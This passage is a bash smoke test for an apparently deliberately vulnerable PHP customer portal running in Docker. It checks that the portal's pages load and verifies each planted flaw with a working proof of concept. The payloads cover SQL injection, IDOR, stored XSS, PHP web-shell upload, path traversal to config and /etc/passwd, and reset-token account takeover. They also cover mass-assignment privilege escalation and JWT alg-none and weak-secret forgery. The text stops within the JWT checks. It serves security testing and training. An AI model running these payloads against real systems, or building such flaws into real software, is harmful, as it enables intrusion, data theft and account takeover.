#!/usr/bin/env bash
#
# Smoke test for the customer portal.
#
# Starts PostgreSQL 12 and the portal (PHP 7.4 + Apache) in Docker, loads a generated seed,
# requests every page (expects HTTP 200 and no PHP diagnostics) and runs the proof of concept
# for each documented weakness in VULNERABILITIES.md.
#
#   tests/smoke.sh                 full run: up, test, down
#   tests/smoke.sh up              start the environment and leave it running
#   tests/smoke.sh test            run the checks against a running environment
#   tests/smoke.sh down            remove containers and network
#
#   DATA_DIR=build/portaltest-insurance tests/smoke.sh     use another generated industry
#   KEEP=1 tests/smoke.sh                                  do not tear down at the end
#
# Host ports: 18082 (web), 18432 (postgres). Containers and network are prefixed bwtest-portal.

set -u

HERE="$(cd "$(dirname "$0")" && pwd)"
APP="$(dirname "$HERE")"
ROOT="$(cd "$APP/../.." && pwd)"
DATA_DIR="${DATA_DIR:-$ROOT/build/sample}"
case "$DATA_DIR" in /*) ;; *) DATA_DIR="$ROOT/$DATA_DIR" ;; esac

NET=bwtest-portal-net
DB=bwtest-portal-db
WEB=bwtest-portal-web
META=bwtest-portal-meta
IMAGE=bwtest-portal-web
WEB_PORT=18082
DB_PORT=18432
BASE="http://127.0.0.1:${WEB_PORT}"
DB_PASS='PortalDb!2024'
JWT_SECRET_VALUE='battleworld'
WORK="$(mktemp -d "${TMPDIR:-/tmp}/bwtest-portal.XXXXXX")"
trap 'rm -rf "$WORK"' EXIT

PASS=0
FAIL=0
FAILED_NAMES=()

say()  { printf '\n== %s\n' "$1"; }
ok()   { PASS=$((PASS + 1)); printf '  ok    %s\n' "$1"; }
bad()  { FAIL=$((FAIL + 1)); FAILED_NAMES+=("$1"); printf '  FAIL  %s\n' "$1"; [ -n "${2:-}" ] && printf '        %s\n' "$2"; return 0; }
psql_q() { docker exec "$DB" psql -U portal_app -d portal -At -c "$1" </dev/null; }

contains() { # name, haystack, needle
  if grep -qF -- "$3" <<<"$2"; then ok "$1"; else bad "$1" "expected to find: $3"; fi
}
lacks() { # name, haystack, needle
  if grep -qF -- "$3" <<<"$2"; then bad "$1" "did not expect: $3"; else ok "$1"; fi
}
equals() { # name, actual, expected
  if [ "$2" = "$3" ]; then ok "$1"; else bad "$1" "expected '$3', got '$2'"; fi
}

PHP_NOISE='(<b>(Warning|Notice|Fatal error|Parse error|Deprecated)</b>|^(PHP )?(Warning|Notice|Fatal error|Parse error|Deprecated): |Stack trace:|Uncaught )'

# page <jar> <path> [expected-code]: GET a page, require the status code and a body free of PHP diagnostics.
page() {
  local jar="$1" path="$2" want="${3:-200}" code
  code=$(curl -s -o "$WORK/body" -w '%{http_code}' -b "$jar" -c "$jar" "$BASE$path")
  if [ "$code" != "$want" ]; then
    bad "GET $path" "HTTP $code (wanted $want)"
  elif grep -Eq "$PHP_NOISE" "$WORK/body"; then
    bad "GET $path" "PHP diagnostics in output: $(grep -Eo "$PHP_NOISE.{0,160}" "$WORK/body" | head -1)"
  else
    ok "GET $path -> $code"
  fi
}

login() { # jar, username, password -> prints "code redirect"
  curl -s -o /dev/null -w '%{http_code} %{redirect_url}' -c "$1" -b "$1" \
    --data-urlencode "username=$2" --data-urlencode "password=$3" "$BASE/login"
}

b64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }

# ---------------------------------------------------------------------------------------------

down() {
  docker rm -f "$WEB" "$DB" "$META" >/dev/null 2>&1
  docker network rm "$NET" >/dev/null 2>&1
  return 0
}

up() {
  [ -f "$DATA_DIR/portal_seed.sql" ] || { echo "missing $DATA_DIR/portal_seed.sql"; exit 2; }
  [ -f "$DATA_DIR/site.json" ] || { echo "missing $DATA_DIR/site.json"; exit 2; }
  down
  say "Starting environment from $DATA_DIR"
  docker network create "$NET" >/dev/null || exit 2

  docker run -d --name "$DB" --network "$NET" --network-alias db -p "127.0.0.1:${DB_PORT}:5432" \
    -e POSTGRES_USER=portal_app -e POSTGRES_PASSWORD="$DB_PASS" -e POSTGRES_DB=portal postgres:12-alpine >/dev/null || exit 2

  docker build -q -f "$HERE/Dockerfile" -t "$IMAGE" "$APP" >/dev/null || { echo "image build failed"; exit 2; }

  # Stand-in metadata service for the SSRF check (needs the Metadata-Flavor header, like the real one).
  docker create --name "$META" --network "$NET" --network-alias metadata.google.internal --entrypoint php "$IMAGE" \
    -S 0.0.0.0:80 /opt/mock-metadata.php >/dev/null || exit 2
  docker cp "$HERE/mock-metadata.php" "$META:/opt/mock-metadata.php" >/dev/null
  docker start "$META" >/dev/null

  cat > "$WORK/config.php" <<EOF
<?php
define('DB_HOST', 'db');
define('DB_PORT', 5432);
define('DB_NAME', 'portal');
define('DB_USER', 'portal_app');
define('DB_PASS', '$DB_PASS');
define('JWT_SECRET', '$JWT_SECRET_VALUE');
define('APP_SECRET', 'ddba7a56342f13aa96f1572b');
define('INTERNAL_API_URL', 'http://10.10.20.20:8000');
define('INTERNAL_API_KEY', 'bw-internal-7ba6e3a81be10af1');
define('LDAP_HOST', '10.10.20.10');
define('LDAP_BIND_USER', 'svc_portal@corp.battleworld.lan');
define('LDAP_BIND_PASS', 'Portal#2023bind');
define('SMTP_HOST', '10.10.10.30');
define('SMTP_USER', 'portal-noreply@battleworld.example.com');
define('SMTP_PASS', 'Mailer#2023');
define('BACKUP_BUCKET', 'bw-smoke-backups');
define('UPLOAD_DIR', '/var/www/portal/public/uploads');
define('SITE_JSON', '/etc/battleworld/site.json');
define('APP_DEBUG', true);
EOF

  docker create --name "$WEB" --network "$NET" -p "127.0.0.1:${WEB_PORT}:80" "$IMAGE" >/dev/null || exit 2
  docker cp "$WORK/config.php" "$WEB:/var/www/portal/config.php" >/dev/null
  docker cp "$WORK/config.php" "$WEB:/var/www/portal/public/config.php.bak" >/dev/null
  docker cp "$DATA_DIR/site.json" "$WEB:/etc/battleworld/site.json" >/dev/null
  docker start "$WEB" >/dev/null

  printf '  waiting for postgres'
  for _ in $(seq 1 60); do
    if docker exec "$DB" psql -U portal_app -d portal -Atc 'select 1' >/dev/null 2>&1; then break; fi
    printf '.'; sleep 1
  done
  echo
  # The entrypoint restarts postgres once after initialisation; wait for the final instance.
  sleep 2
  for _ in $(seq 1 30); do
    if docker exec "$DB" psql -U portal_app -d portal -Atc 'select 1' >/dev/null 2>&1; then break; fi
    sleep 1
  done
  docker exec -i "$DB" psql -U portal_app -d portal -q -v ON_ERROR_STOP=1 < "$DATA_DIR/portal_seed.sql" >/dev/null \
    || { echo "seed load failed"; exit 2; }
  echo "  seed loaded: $(psql_q 'select count(*) from customers') customers, $(psql_q 'select count(*) from users') users"

  # Provisioning creates the seeded documents on disk; do the same here with small placeholder PDFs.
  psql_q 'select stored_name from documents' > "$WORK/stored.txt"
  docker cp "$WORK/stored.txt" "$WEB:/tmp/stored.txt" >/dev/null
  docker exec "$WEB" sh -c 'while read -r n; do [ -n "$n" ] || continue; mkdir -p "/var/www/portal/public/uploads/$(dirname "$n")";
      printf "%%PDF-1.4\n%% seeded document %s\n%%%%EOF\n" "$n" > "/var/www/portal/public/uploads/$n"; done < /tmp/stored.txt;
      chown -R www-data:www-data /var/www/portal/public/uploads /var/www/portal/public/config.php.bak /var/www/portal/config.php'

  printf '  waiting for web'
  for _ in $(seq 1 30); do
    if [ "$(curl -s -o /dev/null -w '%{http_code}' "$BASE/healthz")" = "200" ]; then break; fi
    printf '.'; sleep 1
  done
  echo
  echo "  portal: $BASE   postgres: 127.0.0.1:$DB_PORT"
}

# ---------------------------------------------------------------------------------------------

run_tests() {
  local creds
  creds=$(python3 - "$DATA_DIR/company.json" <<'PY'
import json, sys, shlex
c = json.load(open(sys.argv[1]))
staff = c["portal"]["staff_users"]
admin = next(s for s in staff if s["username"] == "admin")
clerk = next(s for s in staff if s["role"] == "staff")
print("ADMIN_USER=%s" % shlex.quote(admin["username"]))
print("ADMIN_PASS=%s" % shlex.quote(admin["password"]))
print("STAFF_USER=%s" % shlex.quote(clerk["username"]))
print("STAFF_PASS=%s" % shlex.quote(clerk["password"]))
PY
)
  eval "$creds"

  local has_secondary
  has_secondary=$(python3 -c "import json,sys; print(1 if json.load(open(sys.argv[1]))['profile']['portal'].get('secondary_record') else 0)" "$DATA_DIR/site.json")

  # Customer A: signs in during the test. Customer B: the victim of the cross-account checks.
  local row
  row=$(psql_q "select u.username, c.id from users u join customers c on c.id = u.customer_id
                 where u.role = 'customer'
                   and exists (select 1 from records r where r.customer_id = c.id and r.kind = 'primary')
                   and exists (select 1 from invoices i where i.customer_id = c.id and i.status <> 'Paid')
                   and exists (select 1 from payment_methods p where p.customer_id = c.id)
                 order by c.id limit 1")
  A_USER=${row%%|*}; A_ID=${row##*|}
  row=$(psql_q "select u.username, c.id from users u join customers c on c.id = u.customer_id
                 where u.role = 'customer' and c.id <> $A_ID
                   and exists (select 1 from records r where r.customer_id = c.id)
                   and exists (select 1 from documents d where d.customer_id = c.id)
                   and exists (select 1 from payment_methods p where p.customer_id = c.id)
                 order by c.id limit 1")
  B_USER=${row%%|*}; B_ID=${row##*|}
  A_PASS=$(python3 -c "import json,sys; print(next(x['password'] for x in json.load(open(sys.argv[1]))['customers'] if x.get('username') == sys.argv[2]))" "$DATA_DIR/company.json" "$A_USER")
  B_PASS=$(python3 -c "import json,sys; print(next(x['password'] for x in json.load(open(sys.argv[1]))['customers'] if x.get('username') == sys.argv[2]))" "$DATA_DIR/company.json" "$B_USER")

  local A_RECORD A_SECOND A_INVOICE A_OPEN B_RECORD B_INVOICE B_DOC B_TAX B_CARD B_NAME B_NO ADMIN_MD5
  A_RECORD=$(psql_q "select id from records where customer_id = $A_ID and kind = 'primary' order by id limit 1")
  A_SECOND=$(psql_q "select id from records where customer_id = $A_ID and kind = 'secondary' order by id limit 1")
  A_INVOICE=$(psql_q "select id from invoices where customer_id = $A_ID order by id limit 1")
  A_OPEN=$(psql_q "select id from invoices where customer_id = $A_ID and status <> 'Paid' order by id limit 1")
  B_RECORD=$(psql_q "select id from records where customer_id = $B_ID order by id limit 1")
  B_INVOICE=$(psql_q "select id from invoices where customer_id = $B_ID order by id limit 1")
  B_DOC=$(psql_q "select id from documents where customer_id = $B_ID order by id limit 1")
  B_TAX=$(psql_q "select tax_id from customers where id = $B_ID")
  B_CARD=$(psql_q "select card_number from payment_methods where customer_id = $B_ID limit 1")
  B_NAME=$(psql_q "select display_name from customers where id = $B_ID")
  B_NO=$(psql_q "select customer_no from customers where id = $B_ID")
  ADMIN_MD5=$(psql_q "select password_md5 from users where username = 'admin'")
  echo "  customer A: $A_USER (id $A_ID)   customer B: $B_USER (id $B_ID)   staff: $STAFF_USER"

  local JA="$WORK/a.jar" JB="$WORK/b.jar" JADM="$WORK/admin.jar" JSTAFF="$WORK/staff.jar" JANON="$WORK/anon.jar" out code

  # ------------------------------------------------------------------ pages
  say "Public pages"
  for p in /login /register /forgot /api/docs /api/docs/openapi.json /healthz /api/v1/health '/login?debug=1' '/reset?user=nobody&token=x'; do
    page "$JANON" "$p"
  done
  page "$JANON" /no-such-page 404
  out=$(curl -s -o /dev/null -w '%{http_code} %{redirect_url}' "$BASE/dashboard")
  contains "anonymous /dashboard redirects to sign-in" "$out" "302 $BASE/login?next="
  out=$(curl -s "$BASE/login")
  contains "sign-in page uses the portal name from site.json" "$out" "$(python3 -c "import json,sys,html; print(html.escape(json.load(open(sys.argv[1]))['profile']['portal']['name']))" "$DATA_DIR/site.json")"

  say "Customer pages ($A_USER)"
  out=$(login "$JA" "$A_USER" "$A_PASS")
  equals "customer sign-in redirects to the dashboard" "$out" "302 $BASE/dashboard"
  for p in /dashboard /records "/records?status=$(python3 -c "import json,sys,urllib.parse; print(urllib.parse.quote(json.load(open(sys.argv[1]))['profile']['portal']['record']['statuses'][0]))" "$DATA_DIR/site.json")" \
           '/records?sort=status&order=asc' "/records/view?id=$A_RECORD" /invoices '/invoices?status=Paid' '/invoices?sort=total&order=desc' \
           "/invoices/view?id=$A_INVOICE" "/invoices/print?id=$A_INVOICE" /billing/payment-method /documents /messages /messages/compose \
           /search '/search?q=a' /profile '/dashboard?debug=1'; do
    page "$JA" "$p"
  done
  if [ "$has_secondary" = "1" ]; then
    page "$JA" '/records?kind=secondary'
    [ -n "$A_SECOND" ] && page "$JA" "/records/view?id=$A_SECOND"
  fi
  out=$(curl -s -o /dev/null -w '%{http_code}' -b "$JA" "$BASE/admin")
  equals "customer is refused the back office" "$out" "403"

  say "Customer workflows"
  out=$(curl -s -L -b "$JA" -c "$JA" --data-urlencode "subject=Smoke test question" --data-urlencode "body=Hello from the smoke test." "$BASE/messages/compose")
  contains "compose a message" "$out" "Your message was sent"
  local A_THREAD
  A_THREAD=$(psql_q "select max(thread_id) from messages where customer_id = $A_ID")
  page "$JA" "/messages/thread?id=$A_THREAD"
  out=$(curl -s -L -b "$JA" -c "$JA" --data-urlencode "thread_id=$A_THREAD" --data-urlencode "body=Following up." "$BASE/messages/reply")
  contains "reply in a thread" "$out" "Reply sent"

  printf '%%PDF-1.4\n%% smoke upload\n%%%%EOF\n' > "$WORK/statement.pdf"
  out=$(curl -s -L -b "$JA" -c "$JA" -F "doc_type=Other" -F "document=@$WORK/statement.pdf;type=application/pdf" "$BASE/documents/upload")
  contains "upload a PDF" "$out" "was uploaded"
  local A_DOC
  A_DOC=$(psql_q "select max(id) from documents where customer_id = $A_ID")
  out=$(curl -s -b "$JA" "$BASE/documents/download?id=$A_DOC")
  contains "download own document" "$out" "smoke upload"
  out=$(curl -s -o /dev/null -w '%{http_code}' -b "$JA" -F "doc_type=Other" -F "document=@$WORK/statement.pdf;type=application/x-msdownload;filename=tool.exe" "$BASE/documents/upload")
  out=$(curl -s -b "$JA" -c "$JA" "$BASE/documents")
  contains "upload with a disallowed content type is rejected" "$out" "file type is not accepted"

  out=$(curl -s -L -b "$JA" -c "$JA" --data-urlencode "id=$A_OPEN" "$BASE/invoices/pay")
  contains "pay an open invoice with the stored card" "$out" "Payment of"
  equals "invoice is marked paid" "$(psql_q "select status from invoices where id = $A_OPEN")" "Paid"
  out=$(curl -s -L -b "$JA" -c "$JA" --data-urlencode "card_number=4111 1111 1111 1111" --data-urlencode "exp=09/29" --data-urlencode "billing_zip=43215" "$BASE/billing/payment-method")
  contains "replace the stored card" "$out" "payment method has been saved"
  out=$(curl -s -L -b "$JA" -c "$JA" --data-urlencode "customer_id=$A_ID" --data-urlencode "phone=(614) 555-0142" --data-urlencode "city=Columbus" "$BASE/profile")
  contains "update contact details" "$out" "details have been updated"
  equals "profile change is stored" "$(psql_q "select phone from customers where id = $A_ID")" "(614) 555-0142"
  out=$(curl -s -L -b "$JA" -c "$JA" -e "$BASE/profile" --data-urlencode "per_page=25" --data-urlencode "density=compact" --data-urlencode "date_format=Y-m-d" "$BASE/preferences")
  contains "save display preferences" "$out" "Display preferences saved"
  contains "preferences cookie is applied" "$out" "density-compact"
  out=$(curl -s -L -b "$JA" -c "$JA" --data-urlencode "current_password=$A_PASS" --data-urlencode "new_password=Smoke-Test-77" --data-urlencode "confirm_password=Smoke-Test-77" "$BASE/profile/password")
  contains "change password" "$out" "password has been changed"
  out=$(login "$WORK/a2.jar" "$A_USER" "Smoke-Test-77")
  equals "sign in with the new password" "$out" "302 $BASE/dashboard"
  A_PASS="Smoke-Test-77"

  out=$(curl -s -L -c "$WORK/reg.jar" -b "$WORK/reg.jar" --data-urlencode "first_name=Sam" --data-urlencode "last_name=Tester" \
        --data-urlencode "company_name=Tester Holdings LLC" --data-urlencode "email=sam.tester@netpost.example" --data-urlencode "phone=(614) 555-0199" \
        --data-urlencode "dob=1988-04-02" --data-urlencode "username=stester" --data-urlencode "password=Welcome-123" \
        --data-urlencode "password_confirm=Welcome-123" --data-urlencode "terms=1" "$BASE/register")
  contains "self-registration signs the new customer in" "$out" "Welcome to"
  page "$WORK/reg.jar" /dashboard
  page "$WORK/reg.jar" /records
  page "$WORK/reg.jar" /invoices
  page "$WORK/reg.jar" /documents
  page "$WORK/reg.jar" /messages
  page "$WORK/reg.jar" /profile
  out=$(curl -s -o /dev/null -w '%{http_code} %{redirect_url}' -b "$WORK/reg.jar" -c "$WORK/reg.jar" "$BASE/logout")
  contains "sign out" "$out" "302 $BASE/login"
  out=$(curl -s -o /dev/null -w '%{http_code}' -b "$WORK/reg.jar" "$BASE/dashboard")
  equals "session is gone after sign-out" "$out" "302"

  say "Back office pages (admin)"
  out=$(login "$JADM" "$ADMIN_USER" "$ADMIN_PASS")
  equals "P16 default administrator credentials work" "$out" "302 $BASE/admin"
  local THREAD1
  THREAD1=$(psql_q "select min(thread_id) from messages")
  for p in /admin /admin/customers '/admin/customers?q=a' '/admin/customers?page=2' "/admin/customers/view?id=$B_ID" "/admin/customers/view?id=$A_ID" \
           /admin/records '/admin/records?q=a' /admin/invoices '/admin/invoices?status=Overdue' "/admin/invoices/view?id=$B_INVOICE" \
           /admin/messages '/admin/messages?filter=unread' "/admin/messages/thread?id=$THREAD1" /admin/documents /admin/audit \
           '/admin/audit?action=login' "/admin/audit?user=$A_USER" /admin/users '/admin/users?role=customer' '/admin/users?q=admin' /admin/settings \
           /admin/tools '/admin/tools?tab=webhook' '/admin/tools?tab=backup' '/admin?debug=1' "/profile?customer_id=$B_ID" "/records/view?id=$B_RECORD"; do
    page "$JADM" "$p"
  done
  [ "$has_secondary" = "1" ] && page "$JADM" '/admin/records?kind=secondary'
  out=$(curl -s -b "$JADM" "$BASE/admin")
  contains "dashboard renders SVG charts" "$out" '<svg class="chart"'
  contains "dashboard uses the admin title from site.json" "$out" "$(python3 -c "import json,sys,html; print(html.escape(json.load(open(sys.argv[1]))['profile']['portal']['admin_title']))" "$DATA_DIR/site.json")"

  say "Back office workflows"
  out=$(curl -s -L -b "$JADM" -c "$JADM" --data-urlencode "thread_id=$A_THREAD" --data-urlencode "body=Thanks, we are looking into it." "$BASE/admin/messages/reply")
  contains "staff reply to a customer message" "$out" "Reply sent"
  out=$(curl -s -b "$JA" "$BASE/messages/thread?id=$A_THREAD")
  contains "customer sees the staff reply" "$out" "Thanks, we are looking into it."
  local NEW_STATUS
  NEW_STATUS=$(python3 -c "import json,sys; print(json.load(open(sys.argv[1]))['profile']['portal']['record']['statuses'][1])" "$DATA_DIR/site.json")
  curl -s -o /dev/null -b "$JADM" -c "$JADM" --data-urlencode "id=$A_RECORD" --data-urlencode "status=$NEW_STATUS" "$BASE/admin/records/status"
  equals "record status change" "$(psql_q "select status from records where id = $A_RECORD")" "$NEW_STATUS"
  out=$(curl -s -L -b "$JADM" -c "$JADM" --data-urlencode "id=$B_ID" --data-urlencode "notes=Called about billing; smoke test note." "$BASE/admin/customers/notes")
  contains "save internal notes" "$out" "Notes saved"
  out=$(curl -s -L -b "$JADM" -c "$JADM" --data-urlencode "action=create" --data-urlencode "username=smokestaff" --data-urlencode "full_name=Smoke Staff" \
        --data-urlencode "email=smoke.staff@example.com" --data-urlencode "role=staff" --data-urlencode "password=Staff-Pass-1" "$BASE/admin/users/save")
  contains "create a staff user" "$out" "User smokestaff created"
  out=$(curl -s -L -b "$JADM" -c "$JADM" --data-urlencode "settings[max_upload_mb]=20" "$BASE/admin/settings")
  contains "edit a setting" "$out" "Saved 1 setting"
  out=$(curl -s -L -b "$JADM" -c "$JADM" -X POST "$BASE/admin/tools/backup")
  contains "database backup writes a CSV to storage/backups" "$out" "Backup written to storage/backups/customers-"
  out=$(docker exec "$WEB" sh -c 'ls /var/www/portal/storage/backups/*.csv | head -1 | xargs head -c 400')
  contains "backup file contains the customers table" "$out" "customer_no"
  local BACKUP
  BACKUP=$(docker exec "$WEB" sh -c 'ls /var/www/portal/storage/backups/ | grep csv | head -1')
  out=$(curl -s -o /dev/null -w '%{http_code}' -b "$JADM" "$BASE/admin/tools/backup/download?file=$BACKUP")
  equals "backup download" "$out" "200"
  out=$(curl -s -b "$JADM" -c "$JADM" --data-urlencode "host=127.0.0.1" "$BASE/admin/tools/ping")
  contains "connectivity test pings a host" "$out" "packets transmitted"

  say "Staff role ($STAFF_USER)"
  out=$(login "$JSTAFF" "$STAFF_USER" "$STAFF_PASS")
  equals "staff sign-in redirects to the back office" "$out" "302 $BASE/admin"
  page "$JSTAFF" /admin
  page "$JSTAFF" /admin/customers
  page "$JSTAFF" /admin/users 403
  page "$JSTAFF" /admin/settings 403
  page "$JSTAFF" /admin/tools 403

  # ------------------------------------------------------------- vulnerabilities
  say "P01 SQL injection in sign-in"
  out=$(login "$WORK/p01a.jar" "admin' --" "anything")
  equals "admin' -- signs in as admin without the password" "$out" "302 $BASE/admin"
  out=$(curl -s -o /dev/null -w '%{http_code}' -b "$WORK/p01a.jar" "$BASE/admin/users")
  equals "injected session has the admin role" "$out" "200"
  out=$(login "$WORK/p01b.jar" "' OR 1=1 --" "x")
  contains "' OR 1=1 -- bypasses authentication" "$out" "302 $BASE/"
  out=$(curl -s --data-urlencode "username='" --data-urlencode "password=x" "$BASE/login")
  contains "database error is shown when APP_DEBUG is on" "$out" "Database error: ERROR:"
  local t0 t1
  t0=$(date +%s)
  curl -s -o /dev/null --data-urlencode "username='; SELECT pg_sleep(3); --" --data-urlencode "password=x" "$BASE/login"
  t1=$(date +%s)
  if [ $((t1 - t0)) -ge 3 ]; then ok "stacked statement executes (pg_sleep)"; else bad "stacked statement executes (pg_sleep)" "took $((t1 - t0))s"; fi

  say "P02 SQL injection in search and sorting"
  out=$(curl -s -G -b "$JA" --data-urlencode "q=zzzz') UNION SELECT id,username,password_md5,role,email FROM users--" "$BASE/search")
  contains "UNION in search returns password hashes" "$out" "$ADMIN_MD5"
  out=$(curl -s -G -b "$JA" --data-urlencode "sort=CAST((SELECT password_md5 FROM users WHERE username='admin') AS int)" "$BASE/invoices")
  contains "ORDER BY injection on invoices leaks data through the error" "$out" "$ADMIN_MD5"
  out=$(curl -s -G -b "$JA" --data-urlencode "sort=CAST((SELECT current_user::text) AS int)" "$BASE/records")
  contains "ORDER BY injection on records" "$out" 'invalid input syntax for type integer: &quot;portal_app&quot;'
  out=$(curl -s -G -b "$JA" --data-urlencode "order=, (SELECT 1/0)" "$BASE/invoices")
  contains "order parameter is injectable as well" "$out" "division by zero"
  t0=$(date +%s)
  curl -s -o /dev/null -G -b "$JA" --data-urlencode "sort=id; SELECT pg_sleep(3)--" "$BASE/records"
  t1=$(date +%s)
  if [ $((t1 - t0)) -ge 3 ]; then ok "stacked statement through sort"; else bad "stacked statement through sort" "took $((t1 - t0))s"; fi

  say "P03 insecure direct object references"
  out=$(curl -s -b "$JA" "$BASE/invoices/view?id=$B_INVOICE")
  contains "customer A reads customer B's invoice" "$out" "$B_NO"
  out=$(curl -s -b "$JA" "$BASE/records/view?id=$B_RECORD")
  contains "customer A reads customer B's record" "$out" "$B_NO"
  out=$(curl -s -o "$WORK/bdoc" -w '%{http_code}' -b "$JA" "$BASE/documents/download?id=$B_DOC")
  equals "customer A downloads customer B's document" "$out" "200"
  contains "downloaded file is the seeded document" "$(cat "$WORK/bdoc")" "seeded document"
  out=$(curl -s -b "$JA" "$BASE/profile?customer_id=$B_ID")
  contains "customer A reads customer B's profile and tax ID" "$out" "$B_TAX"
  curl -s -o /dev/null -b "$JA" --data-urlencode "customer_id=$B_ID" --data-urlencode "notes=changed by customer A" "$BASE/profile"
  equals "customer A can modify customer B's record" "$(psql_q "select notes from customers where id = $B_ID")" "changed by customer A"

  say "P04 stored cross-site scripting"
  curl -s -o /dev/null -b "$JA" --data-urlencode "subject=<script>alert('xss-subject')</script>" \
       --data-urlencode "body=<img src=x onerror=alert('xss-body')>" "$BASE/messages/compose"
  local X_THREAD
  X_THREAD=$(psql_q "select max(thread_id) from messages where customer_id = $A_ID")
  out=$(curl -s -b "$JA" "$BASE/messages/thread?id=$X_THREAD")
  contains "payload is unescaped in the customer thread" "$out" "<script>alert('xss-subject')</script>"
  out=$(curl -s -b "$JADM" "$BASE/admin/messages")
  contains "subject is unescaped in the staff inbox" "$out" "<script>alert('xss-subject')</script>"
  contains "body is unescaped in the staff inbox" "$out" "<img src=x onerror=alert('xss-body')>"
  out=$(curl -s -b "$JADM" "$BASE/admin/messages/thread?id=$X_THREAD")
  contains "payload is unescaped in the staff thread view" "$out" "<img src=x onerror=alert('xss-body')>"
  curl -s -o /dev/null -b "$JA" --data-urlencode "customer_id=$A_ID" --data-urlencode "display_name=<svg onload=alert('xss-name')>" "$BASE/profile"
  out=$(curl -s -G -b "$JADM" --data-urlencode "q=svg" "$BASE/admin/customers")
  contains "display name is unescaped in the staff customer list" "$out" "<svg onload=alert('xss-name')>"

  say "P05 unrestricted file upload"
  printf '<?php echo "bw-upload-rce:" . shell_exec("id"); ?>' > "$WORK/invoice-copy.php"
  out=$(curl -s -L -b "$JA" -c "$JA" -F "doc_type=Other" -F "document=@$WORK/invoice-copy.php;type=application/pdf" "$BASE/documents/upload")
  contains "PHP file accepted with Content-Type application/pdf" "$out" "was uploaded"
  out=$(curl -s "$BASE/uploads/$A_ID/invoice-copy.php")
  contains "uploaded PHP file executes from the web root" "$out" "bw-upload-rce:uid="

  say "P06 path traversal in download.php"
  out=$(curl -s -G -b "$JA" --data-urlencode "file=../../config.php" "$BASE/download.php")
  contains "download.php?file=../../config.php returns the configuration" "$out" "define('DB_PASS'"
  out=$(curl -s -G -b "$JA" --data-urlencode "file=../../../../../etc/passwd" "$BASE/download.php")
  contains "download.php reads /etc/passwd" "$out" "root:x:0:0"
  page "$JA" "/download.php?file=$(psql_q "select stored_name from documents where customer_id = $B_ID limit 1")"

  say "P07 weak authentication"
  out=$(curl -s --data-urlencode "username=no-such-user-xyz" --data-urlencode "password=x" "$BASE/login")
  contains "unknown username has its own error" "$out" "could not find an account with that username"
  out=$(curl -s --data-urlencode "username=$B_USER" --data-urlencode "password=wrong" "$BASE/login")
  contains "wrong password has its own error" "$out" "password you entered is incorrect"
  out=$(curl -s --data-urlencode "username=no-such-user-xyz" "$BASE/forgot")
  contains "forgot-password confirms unknown usernames" "$out" "No account is registered"
  out=$(curl -s --data-urlencode "username=$B_USER" "$BASE/forgot")
  contains "forgot-password confirms existing usernames" "$out" "We sent a reset link"
  for _ in $(seq 1 25); do curl -s -o /dev/null --data-urlencode "username=$B_USER" --data-urlencode "password=guess" "$BASE/login"; done
  out=$(login "$JB" "$B_USER" "$B_PASS")
  equals "no lockout after 25 failed attempts" "$out" "302 $BASE/dashboard"
  equals "passwords are unsalted MD5" "$ADMIN_MD5" "$(printf '%s' "$ADMIN_PASS" | openssl md5 | awk '{print $NF}')"

  say "P08 predictable password reset token"
  curl -s -o /dev/null --data-urlencode "username=$STAFF_USER" "$BASE/forgot"
  local TOKEN
  TOKEN=$(printf '%s%s' "$STAFF_USER" "$(date -u +%Y%m%d)" | openssl md5 | awk '{print $NF}')
  equals "stored token equals md5(username + date)" "$(psql_q "select reset_token from users where username = '$STAFF_USER'")" "$TOKEN"
  page "$JANON" "/reset?user=$STAFF_USER&token=$TOKEN"
  out=$(curl -s -L -c "$WORK/p08.jar" -b "$WORK/p08.jar" --data-urlencode "user=$STAFF_USER" --data-urlencode "token=$TOKEN" \
        --data-urlencode "password=Taken-Over-1" --data-urlencode "password_confirm=Taken-Over-1" "$BASE/reset")
  contains "password reset with the computed token" "$out" "password has been changed"
  out=$(login "$WORK/p08.jar" "$STAFF_USER" "Taken-Over-1")
  equals "account takeover: sign in with the attacker's password" "$out" "302 $BASE/admin"
  contains "reset mail is only spooled locally" "$(docker exec "$WEB" tail -n 3 /var/www/portal/storage/logs/mail.log)" "/reset?user=$STAFF_USER"

  say "P09 mass assignment"
  out=$(curl -s -o /dev/null -w '%{http_code}' -c "$WORK/p09a.jar" -b "$WORK/p09a.jar" --data-urlencode "first_name=Eve" --data-urlencode "last_name=Root" \
        --data-urlencode "company_name=Root LLC" --data-urlencode "email=eve.root@netpost.example" --data-urlencode "username=everoot" \
        --data-urlencode "password=Welcome-123" --data-urlencode "password_confirm=Welcome-123" --data-urlencode "terms=1" \
        --data-urlencode "role=admin" "$BASE/register")
  equals "registration with role=admin creates an administrator" "$(psql_q "select role from users where username = 'everoot'")" "admin"
  out=$(curl -s -o /dev/null -w '%{http_code}' -b "$WORK/p09a.jar" "$BASE/admin/settings")
  equals "self-registered administrator opens the settings page" "$out" "200"
  login "$WORK/p09b.jar" "stester" "Welcome-123" >/dev/null
  out=$(curl -s -o /dev/null -w '%{http_code}' -b "$WORK/p09b.jar" "$BASE/admin/users")
  equals "ordinary customer is refused before the profile update" "$out" "403"
  curl -s -o /dev/null -b "$WORK/p09b.jar" --data-urlencode "phone=(614) 555-0111" --data-urlencode "role=admin" "$BASE/profile"
  out=$(curl -s -o /dev/null -w '%{http_code}' -b "$WORK/p09b.jar" "$BASE/admin/users")
  equals "profile update with role=admin escalates the session" "$out" "200"

  say "P10 JWT flaws"
  local EXP H P NONE_TOKEN SIG HS_TOKEN LEGIT
  EXP=$(( $(date +%s) + 3600 ))
  H=$(printf '{"typ":"JWT","alg":"none"}' | b64url)
  P=$(printf '{"sub":1,"username":"admin","role":"admin","customer_id":null,"exp":%s}' "$EXP" | b64url)
  NONE_TOKEN="$H.$P."
  out=$(curl -s -H "Authorization: Bearer $NONE_TOKEN" "$BASE/api/v1/users")
  contains "alg none token is accepted for an admin endpoint" "$out" "\"password_md5\":\"$ADMIN_MD5\""
  H=$(printf '{"typ":"JWT","alg":"HS256"}' | b64url)
  P=$(printf '{"sub":999999,"username":"ghost","role":"admin","customer_id":%s,"exp":%s}' "$B_ID" "$EXP" | b64url)
  SIG=$(printf '%s' "$H.$P" | openssl dgst -sha256 -hmac "$JWT_SECRET_VALUE" -binary | b64url)
  HS_TOKEN="$H.$P.$SIG"
  out=$(curl -s -H "Authorization: Bearer $HS_TOKEN" "$BASE/api/v1/settings")
  contains "token forged with the weak secret is accepted" "$out" '"ldap_bind_password"'
